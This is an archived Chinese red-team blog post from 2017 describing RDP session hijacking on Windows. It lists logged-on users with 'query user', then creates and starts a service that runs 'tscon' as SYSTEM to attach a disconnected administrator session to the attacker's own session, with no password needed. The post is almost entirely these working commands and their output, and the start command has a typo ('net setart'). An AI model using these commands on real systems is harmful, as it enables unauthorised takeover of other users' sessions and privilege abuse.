---
title: windows切换其他登陆用户
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/change_user.html
published_at: '2017-03-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 查看用户:123456C:\Windows\system32>query user USERNAME SESSIONNAME ID STATE IDLE TIME LOGON TIME administrator 1 Disc
  1 3/12/2017 3:07 P
license: 版权归原作者所有
content_hash: sha256:e2064fd27dc3e16185b8825b2cb89be8d5d9287ab8d5d2b51aa5d85c29b63c43
---

> **原文标题**：windows切换其他登陆用户
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/change_user.html>
> **发布日期**：2017-03-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

查看用户:

```routeros
C:\Windows\system32>query user
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 administrator                             1  Disc            1  3/12/2017 3:07 PM
>localadmin            rdp-tcp#55          2  Active          .  3/12/2017 3:10 PM

C:\Windows\system32>
```

创建服务：

```mipsasm
C:\Windows\system32>sc create sesshijack binpath= "cmd.exe /k tscon 1 /dest:rdp-tcp#55"
[SC] CreateService SUCCESS
```

启动服务：

```dos
net setart sesshijack
```

细节：
<http://www.korznikov.com/2017/03/0-day-or-feature-privilege-escalation.html>
